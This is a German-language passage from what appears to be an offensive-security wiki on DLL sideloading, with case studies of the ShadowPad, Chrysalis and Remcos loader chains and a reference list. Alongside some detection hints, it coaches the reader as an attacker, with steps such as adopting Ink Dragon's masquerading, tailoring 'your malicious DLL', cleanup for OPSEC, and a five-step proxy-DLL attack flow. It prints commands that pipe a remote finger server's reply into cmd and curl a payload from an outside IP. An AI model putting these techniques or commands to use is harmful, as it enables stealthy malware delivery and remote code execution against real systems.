## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Signierte Triade + verschlüsselte Payloads (Fallstudie ShadowPad)

Check Point beschrieb, wie Ink Dragon ShadowPad mithilfe einer **Triade aus drei Dateien** einschleust, um sich als legitime Software zu tarnen und gleichzeitig die Kern-Payload auf der Festplatte verschlüsselt zu halten:<sup>[[12]](#references)</sup>

1. **Signierte Host-EXE** – Anbieter wie AMD, Realtek oder NVIDIA werden missbraucht (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Die Angreifer benennen die ausführbare Datei um, sodass sie wie eine Windows-Binärdatei aussieht (zum Beispiel `conhost.exe`), aber die Authenticode-Signatur bleibt gültig.
2. **Schädliche Loader-DLL** – wird neben der EXE unter einem erwarteten Namen abgelegt (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Die DLL ist üblicherweise eine mit dem ScatterBrain-Framework verschleierte MFC-Binärdatei. Ihre einzige Aufgabe besteht darin, das verschlüsselte Blob zu finden, es zu entschlüsseln und ShadowPad per Reflective Loading in den Speicher abzubilden.
3. **Verschlüsseltes Payload-Blob** – wird häufig als `<name>.tmp` im selben Verzeichnis gespeichert. Nachdem die entschlüsselte Payload in den Speicher abgebildet wurde, löscht der Loader die TMP-Datei, um forensische Spuren zu beseitigen.

Hinweise zu den Vorgehensweisen:

* Durch das Umbenennen der signierten EXE (während der ursprüngliche Wert `OriginalFileName` im PE-Header erhalten bleibt) kann sie sich als Windows-Binärdatei tarnen und zugleich die Herstellersignatur behalten. Übernimm daher Ink Dragons Vorgehensweise, scheinbare `conhost.exe`-Binärdateien abzulegen, bei denen es sich in Wirklichkeit um AMD-/NVIDIA-Hilfsprogramme handelt.
* Da die ausführbare Datei vertrauenswürdig bleibt, müssen die meisten Allowlisting-Kontrollen lediglich sicherstellen, dass deine schädliche DLL daneben liegt. Konzentriere dich darauf, die Loader-DLL anzupassen; der signierte übergeordnete Prozess kann in der Regel unverändert ausgeführt werden.
* Der ShadowPad-Entschlüsseler erwartet, dass sich das TMP-Blob neben dem Loader befindet und beschreibbar ist, damit er die Datei nach dem Abbilden auf null setzen kann. Lass das Verzeichnis beschreibbar, bis die Payload geladen ist; sobald sie sich im Speicher befindet, kann die TMP-Datei aus OPSEC-Gründen sicher gelöscht werden.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Nutzlast in einem modifizierten Side-Loading-Host eingebettet

Anders als bei einem Side-Loading-Layout mit einem separaten verschlüsselten Blob speichert diese Variante XOR-verschlüsselten Shellcode **in einer modifizierten Host-Executable**. Wenn die Executable die benachbarte Loader-DLL per Side-Loading lädt, liest die DLL diese eingebettete Stufe aus, entschlüsselt sie und führt sie im Arbeitsspeicher aus. Beide Dateien werden benötigt: Wird die modifizierte Executable durch eine unveränderte Kopie ersetzt, geht die eingebettete Stufe verloren. Gehen Sie nicht davon aus, dass der Host seine ursprüngliche Signatur oder seinen ursprünglichen Hash beibehält.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS-Stager + Sideloading-Kette mit bereitgestelltem Archiv (Finger → tar/curl → WMI)

Angreifer kombinieren DLL-Sideloading mit LOLBAS, sodass das einzige benutzerdefinierte Artefakt auf der Festplatte die schädliche DLL neben der vertrauenswürdigen EXE ist:<sup>[[1]](#references)</sup>

- **Remote-Befehlsloader (Finger):** Verstecktes PowerShell startet `cmd.exe /c`, ruft Befehle von einem Finger-Server ab und leitet sie an `cmd` weiter:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` ruft Text über TCP/79 ab; `| cmd` führt die Serverantwort aus, sodass Angreifer die zweite Stufe serverseitig austauschen können.

- **Integrierter Download und Entpacken:** Lade ein Archiv mit einer harmlosen Dateiendung herunter, entpacke es und lege das Sideload-Ziel samt DLL in einem zufällig benannten Ordner unter `%LocalAppData%` ab:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` blendet den Fortschritt aus und folgt Weiterleitungen; `tar -xf` verwendet das in Windows integrierte tar.

- **WMI-/CIM-Start:** Starte die EXE über WMI, damit die Telemetrie einen von CIM erstellten Prozess anzeigt, während dieser die daneben liegende DLL lädt:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Funktioniert mit Binärdateien, die lokale DLLs bevorzugen (z. B. `intelbq.exe`, `nearby_share.exe`); die Payload (z. B. Remcos) wird unter dem vertrauenswürdigen Namen ausgeführt.

- **Jagd:** Erzeuge einen Alarm für `forfiles`, wenn `/p`, `/m` und `/c` gemeinsam auftreten; außerhalb von Admin-Skripten ist das ungewöhnlich.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Fallstudie: NSIS-Dropper + Sideloading des Bitdefender Submission Wizard (Chrysalis)

Bei einem kürzlich erfolgten Eindringen von Lotus Blossom wurde eine vertrauenswürdige Update-Kette missbraucht, um einen mit NSIS gepackten Dropper auszuliefern, der DLL-Sideloading sowie vollständig im Speicher ausgeführte Payloads vorbereitete.<sup>[[13]](#references)</sup>

Ablauf der Vorgehensweise
- `update.exe` (NSIS) erstellt `%AppData%\Bluetooth`, markiert es als **HIDDEN**, legt eine umbenannte Bitdefender Submission Wizard-`BluetoothService.exe`, eine schädliche `log.dll` und ein verschlüsseltes Blob `BluetoothService` ab und startet anschließend die EXE.
- Die Host-EXE importiert `log.dll` und ruft `LogInit`/`LogWrite` auf. `LogInit` lädt den Blob per mmap; `LogWrite` entschlüsselt ihn mit einem benutzerdefinierten LCG-basierten Stream (Konstanten **0x19660D** / **0x3C6EF35F**, Schlüsselmaterial abgeleitet von einem vorherigen Hash), überschreibt den Puffer mit Shellcode im Klartext, gibt temporäre Daten frei und springt zu ihm.
- Um eine IAT zu vermeiden, löst der Loader APIs auf, indem er Exportnamen mit **FNV-1a-Basis 0x811C9DC5 + Primzahl 0x1000193** hasht, anschließend ein Avalanche-Mischen im Murmur-Stil (**0x85EBCA6B**) anwendet und mit gesalzenen Ziel-Hashes vergleicht.

Haupt-Shellcode (Chrysalis)
- Entschlüsselt ein PE-ähnliches Hauptmodul, indem er in fünf Durchläufen wiederholt Addition/XOR/Subtraktion mit dem Schlüssel `gQ2JR&9;` ausführt, und lädt dann dynamisch `Kernel32.dll` → `GetProcAddress`, um die Importauflösung abzuschließen.
- Stellt DLL-Namenszeichenfolgen zur Laufzeit mithilfe zeichenweiser Bitrotationen und XOR-Transformationen wieder her und lädt dann `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Verwendet einen zweiten Resolver, der die **PEB → InMemoryOrderModuleList** durchläuft, jede Exporttabelle in 4-Byte-Blöcken parst und dabei Murmur-artiges Mischen anwendet; nur wenn der Hash nicht gefunden wird, greift er auf `GetProcAddress` zurück.

Eingebettete Konfiguration und C2
- Die Konfiguration befindet sich in der abgelegten Datei `BluetoothService` bei **Offset 0x30808** (Größe **0x980**) und wird mit dem RC4-Schlüssel `qwhvb^435h&*7` entschlüsselt; dadurch werden die C2-URL und der User-Agent sichtbar.
- Beacons erstellen ein durch Punkte getrenntes Hostprofil, stellen das Tag `4Q` voran und verschlüsseln es anschließend mit RC4 und dem Schlüssel `vAuig34%^325hGV`, bevor sie es über HTTPS an `HttpSendRequestA` übermitteln. Antworten werden per RC4 entschlüsselt und anhand eines Tag-Switches verarbeitet (`4T` Shell, `4V` Prozessausführung, `4W/4X` Dateischreibvorgang, `4Y` Lesen/Exfiltration, `4\\` Deinstallation, `4` Laufwerks-/Dateiauflistung und Fälle mit blockweiser Übertragung).
- Der Ausführungsmodus wird durch CLI-Argumente gesteuert: keine Argumente = Persistenz installieren (Dienst/Run-Schlüssel), die auf `-i` verweist; `-i` startet sich selbst mit `-k` neu; `-k` überspringt die Installation und führt die Nutzlast aus.

Beobachteter alternativer Loader
- Bei demselben Eindringen wurden Tiny C Compiler abgelegt und `svchost.exe -nostdlib -run conf.c` aus `C:\ProgramData\USOShared\` ausgeführt; `libtcc.dll` befand sich daneben. Der vom Angreifer bereitgestellte C-Quellcode enthielt Shellcode, wurde kompiliert und im Arbeitsspeicher ausgeführt, ohne eine PE-Datei auf der Festplatte abzulegen. Reproduzieren lässt sich dies mit:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Diese TCC-basierte Kompilier- und Ausführungsphase importierte zur Laufzeit `Wininet.dll` und lud einen Shellcode der zweiten Stufe von einer fest codierten URL herunter. So entstand ein flexibler Loader, der sich als Compilerlauf tarnt.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Sideloading über signierte Hosts mit Export-Proxying und Parken des Host-Threads

Einige DLL-Sideloading-Ketten umfassen **Stabilitätsmaßnahmen** , damit der legitime Host lange genug aktiv bleibt, um spätere Stufen sauber zu laden, statt nach dem Laden der bösartigen DLL abzustürzen.<sup>[[11]](#references)</sup>

Beobachtetes Muster
- Eine vertrauenswürdige EXE wird neben einer bösartigen DLL abgelegt, die den erwarteten Abhängigkeitsnamen trägt, etwa `version.dll`.
- Die bösartige DLL **leitet alle erwarteten Exporte weiter** an die echte System-DLL (zum Beispiel `%SystemRoot%\\System32\\version.dll`), sodass die Importauflösung weiterhin gelingt und der Hostprozess funktionsfähig bleibt.
- Nach dem Laden **patcht die bösartige DLL den Einstiegspunkt des Hosts** , sodass der Hauptthread in eine Endlosschleife mit `Sleep` gerät, anstatt sich zu beenden oder Codepfade auszuführen, die den Prozess terminieren würden.
- Ein neuer Thread übernimmt die eigentliche bösartige Arbeit: Er entschlüsselt den Namen oder Pfad der DLL der nächsten Stufe (häufig per RC4/XOR) und startet sie dann mit `LoadLibrary`.

Warum das wichtig ist
- Normales DLL-Proxying erhält die API-Kompatibilität, garantiert jedoch nicht, dass der Host lange genug aktiv bleibt, damit spätere Stufen ausgeführt werden können.
- Den Hauptthread in `Sleep(INFINITE)` anzuhalten, ist eine einfache Möglichkeit, den signierten Prozess resident zu halten, während der Loader in einem Worker-Thread Entschlüsselung, Staging oder den Netzwerk-Bootstrap ausführt.
- Wer nur nach einer verdächtigen `DllMain` sucht, übersieht dieses Muster möglicherweise, wenn das interessante Verhalten erst einsetzt, nachdem der Host-Einstiegspunkt gepatcht wurde und ein sekundärer Thread startet.

Minimaler Ablauf
1. Kopieren Sie die signierte Host-EXE und ermitteln Sie die DLL, die sie aus dem lokalen Verzeichnis lädt.
2. Erstellen Sie eine Proxy-DLL, die dieselben Funktionen exportiert und Aufrufe an die legitime DLL weiterleitet.
3. Erstellen Sie in `DllMain(DLL_PROCESS_ATTACH)` einen Worker-Thread.
4. Patchen Sie von diesem Thread aus den Host-Einstiegspunkt oder die Startfunktion des Hauptthreads so, dass sie in einer Schleife `Sleep` aufruft.
5. Entschlüsseln Sie den Namen/die Konfiguration der nächsten DLL-Stufe und rufen Sie `LoadLibrary` auf oder laden Sie die Payload per manuellem Mapping.

Ansatzpunkte für die Abwehr
- Signierte Prozesse, die `version.dll` oder ähnlich verbreitete Bibliotheken aus ihrem eigenen Anwendungsverzeichnis statt aus `System32` laden.
- Speicher-Patches am Prozesseinstiegspunkt kurz nach dem Laden des Images, insbesondere Sprünge/Aufrufe, die zu `Sleep`/`SleepEx` umgeleitet werden.
- Von einer Proxy-DLL erstellte Threads, die sofort `LoadLibrary` für eine zweite DLL mit entschlüsseltem Namen aufrufen.
- Proxy-DLLs, die alle Exporte weiterleiten und neben ausführbaren Dateien von Anbietern in beschreibbaren Staging-Verzeichnissen wie `ProgramData`, `%TEMP%` oder entpackten Archivpfaden abgelegt werden.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Red Canary – Intelligence Insights: Januar 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 – Rechteausweitung mit TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store – TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL-Hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – DLL-Hijacking unter Windows. Einfaches C-Beispiel.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore setzt neue Malware ein, die auf Europa abzielt](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: Wenn DLL-Hijacking auf Windows-Hilfsprogramme trifft](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals-Prozessmonitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Digitale Doppelgänger: Anatomie sich wandelnder Identitätsvortäuschungskampagnen, die Gh0st RAT verbreiten](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Zusammenlaufende Interessen: Analyse von Bedrohungsclustern, die eine südostasiatische Regierung ins Visier nehmen](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Einblick in Ink Dragon: Das Relay-Netzwerk und die internen Abläufe einer verdeckten Offensivoperation enthüllt](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Die Chrysalis-Backdoor: Ein tiefer Einblick in das Toolkit von Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL-Hijacking-Kette](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Verfolgung der Spionagekampagnen 2026 der iranischen APT-Gruppe Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>`-Element](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Schnell und furios: Operationen von Nimbus Manticore während des iranischen Konflikts](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Aufgabenaktionen](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 nimmt Regierungen und kritische Infrastruktur in Südostasien ins Visier](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Rekonstruktion und Erkennung von Windows-DLL-Suchreihenfolgen-Hijacking mit Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Erstellen nativer Bibliotheken mit Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native Exporte mit Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Suchreihenfolge für DLLs (Dynamic-Link Libraries)](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE-Format](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Aufdeckung einer in legitimer Software eingebetteten SectopRAT-Variante](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOW stehlen (Teil eins)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Aktion FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – XAML-basiertes .NET-Ladeframework NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks kapert den Markenwerbemechanismus der Sogou-Eingabemethode](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Unit 42 – QUIC and Covert: Neue HTTP/3-gestützte RATs zielen auf Regierungen in Südostasien](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
